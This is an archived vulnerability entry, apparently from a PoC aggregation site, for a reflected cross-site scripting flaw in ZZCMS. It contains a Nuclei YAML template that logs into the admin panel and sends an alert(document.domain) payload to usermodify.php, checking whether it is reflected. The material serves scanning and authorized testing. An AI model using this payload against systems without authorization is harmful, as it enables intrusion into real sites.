---
title: 'zzcms-xss: ZZCMS - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: zzcms
product: ZZCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zzcms-xss.yaml
biupoc_url: https://poc.biu.life/ti/GTNxzJeVw4m1tIMxpXGRMTs67RKeY9uZxv_MJ9G5Y5aJF8Jv58exsCUQrDQqDkL6iDT-PIm_Bea51ow2AAgl
references:
- https://github.com/NS-Sp4ce/ZZCMS-XSS/blob/master/xss.md
- https://nvd.nist.gov/vuln/detail/CVE-2024-43005
- https://nvd.nist.gov/vuln/detail/CVE-2024-43009
- https://nvd.nist.gov/vuln/detail/CVE-2025-1949
- https://vuldb.com/submit/508909
- https://github.com/zzb1999/CVE/blob/master/zzcms/XSS.md
- https://pentest-tools.com/vulnerabilities-exploits/zzcms-register-nodbphp-cross-site-scripting_27082
- https://cvefeed.io/vuln/detail/CVE-2025-1949
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2020/CVE-2020-20285.yaml
- https://cert.kenet.or.ke/cve-2024-44819-zzcms-cross-site-scripting-xss
- https://s4e.io/tools/zzcms-cross-site-scripting-xss-cve-2020-20285
---

# zzcms-xss: ZZCMS - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GTNxzJeVw4m1tIMxpXGRMTs67RKeY9uZxv_MJ9G5Y5aJF8Jv58exsCUQrDQqDkL6iDT-PIm_Bea51ow2AAgl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ZZCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ZZCMS contains a cross-site scripting vulnerability. An attacker can execute arbitrary script and thus steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: zzcms-xss

info:
  name: ZZCMS - Cross-Site Scripting
  author: ritikchaddha
  severity: high
  description: ZZCMS contains a cross-site scripting vulnerability. An attacker can execute arbitrary script and thus steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://github.com/JcQSteven/blog/issues/20
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 2
  tags: zzcms,xss,authenticated,vuln

http:
  - raw:
      - |
        POST /admin/logincheck.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        admin={{username}}&pass={{password}}
      - |
        GET /admin/usermodify.php?id=1%22%2balert(document.domain)%2b%22 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "contains(header_2, 'text/html')"
          - "status_code_2 == 200"
          - 'contains(body_2, "参数 1\"+alert(document.domain)+")'
        condition: and
# digest: 4a0a00473045022046fd8bcb756a4a7c4ff482de89563f37ef7dcacbaf1c02bfc9d738de95e8484a0221009206db34650a5362e566049ca80200444f1f25e9b654aa472cdb2b08256e6fee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zzcms-xss-zzcms-cross-site-scripting.yaml`](../../pocs/2025/2025_zzcms-xss-zzcms-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zzcms-xss.yaml
- https://github.com/NS-Sp4ce/ZZCMS-XSS/blob/master/xss.md
- https://nvd.nist.gov/vuln/detail/CVE-2024-43005
- https://nvd.nist.gov/vuln/detail/CVE-2024-43009
- https://nvd.nist.gov/vuln/detail/CVE-2025-1949
- https://vuldb.com/submit/508909
- https://github.com/zzb1999/CVE/blob/master/zzcms/XSS.md
- https://pentest-tools.com/vulnerabilities-exploits/zzcms-register-nodbphp-cross-site-scripting_27082
- https://cvefeed.io/vuln/detail/CVE-2025-1949
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2020/CVE-2020-20285.yaml
- https://cert.kenet.or.ke/cve-2024-44819-zzcms-cross-site-scripting-xss
- https://s4e.io/tools/zzcms-cross-site-scripting-xss-cve-2020-20285
